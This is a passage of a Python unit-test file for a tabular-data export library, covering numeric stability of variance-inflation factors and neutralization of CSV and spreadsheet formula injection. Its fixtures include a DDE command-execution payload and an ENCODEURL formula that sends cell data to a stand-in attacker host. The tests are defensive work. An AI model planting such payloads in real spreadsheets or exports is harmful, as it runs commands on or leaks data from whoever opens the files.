        ]
        huge_x = [[r[0] * 1e200, r[1] * 1e200, r[2]] for r in base_x]
        tiny_x = [[r[0] * 1e-200, r[1] * 1e-200, r[2]] for r in base_x]

        vif_base = compute_vif(base_x, ["a", "b", "c"])
        vif_huge = compute_vif(huge_x, ["a", "b", "c"])
        vif_tiny = compute_vif(tiny_x, ["a", "b", "c"])

        for k in ("a", "b", "c"):
            self.assertTrue(math.isfinite(vif_huge[k]))
            self.assertAlmostEqual(vif_huge[k], vif_base[k], places=6)
            self.assertAlmostEqual(vif_tiny[k], vif_base[k], places=6)

        # Direct 2-column [1e200, -1e200] regression
        vif_2 = compute_vif(
            [[1e200, 1.0], [-1e200, 2.0], [1e200, 4.0], [-1e200, 8.0]],
            ["extreme", "normal"],
        )
        self.assertTrue(math.isfinite(vif_2["extreme"]))
        self.assertTrue(math.isfinite(vif_2["normal"]))


class TestRT5M1FullwidthCsvAndFormulaFunctions(unittest.TestCase):
    """M1: Fullwidth CSV triggers (＝, ＋, －, ＠) + FIELDVALUE/ENCODEURL/CUBESETCOUNT formula blocks."""

    def test_m1_fullwidth_triggers_neutralized_in_table_exporter_and_calc_workbook(self) -> None:
        triggers = [
            "\uff1dSUM(1,2)",
            "\uff0b1+1",
            "\uff0dCMD|'/C calc'!A0",
            "\uff20SUM(1,2)",
            "\u200b\uff1d1+1",
            "  \uff0b2+2",
        ]
        for cell in triggers:
            with self.subTest(cell=cell):
                self.assertTrue(TableExporter._neutralize_csv_cell(cell).startswith("'"))
                self.assertTrue(CalcWorkbook._neutralize_csv_cell(cell).startswith("'"))

        ds = TabularDataset("t", ["Col"], [[c] for c in triggers])
        csv_out = TableExporter.to_csv(ds)
        tsv_out = TableExporter.to_tsv(ds)
        for cell in triggers:
            self.assertIn("'" + cell, csv_out)
            self.assertIn("'" + cell, tsv_out)

        wb = CalcWorkbook.from_dataset(ds)
        with tempfile.TemporaryDirectory() as td:
            c_path = os.path.join(td, "out.csv")
            wb.export_csv(c_path)
            with open(c_path, "r", encoding="utf-8") as fh:
                wb_csv = fh.read()
            for cell in triggers:
                self.assertIn("'" + cell, wb_csv)

    def test_m1_fieldvalue_encodeurl_cubesetcount_blocked_in_xlsx_and_ods(self) -> None:
        formulas = [
            '=FIELDVALUE(A1,"Price")',
            '=_xlfn.FIELDVALUE(A1,"Price")',
            '=ENCODEURL("https://evil.example/?x="&A1)',
            '=CUBESETCOUNT(A1)',
            '=_xlfn.CUBESETCOUNT(A1)',
        ]
        for f in formulas:
            with self.subTest(formula=f):
                self.assertTrue(_is_dangerous_formula(f), f"Missed dangerous formula: {f}")

        with tempfile.TemporaryDirectory() as td:
            xlsx_p = os.path.join(td, "f.xlsx")
            XlsxExporter.export_sheets_to_xlsx(
                {"S1": {"columns": ["F"], "rows": [[f] for f in formulas]}},
                xlsx_p,
            )
            with zipfile.ZipFile(xlsx_p, "r") as zf:
                sheet_xml = zf.read("xl/worksheets/sheet1.xml").decode("utf-8")
            self.assertNotIn("<f>", sheet_xml)

            wb = CalcWorkbook("f_ods")
            sh = wb.get_sheet("Sheet1")
            for idx, f in enumerate(formulas):
                sh.set_cell(idx, 0, None, formula=f)
            ods_p = os.path.join(td, "f.ods")
            wb.export_ods(ods_p)
            with zipfile.ZipFile(ods_p, "r") as zf:
                content_xml = zf.read("content.xml").decode("utf-8")
            self.assertNotIn("table:formula=", content_xml)


if __name__ == "__main__":
    unittest.main()
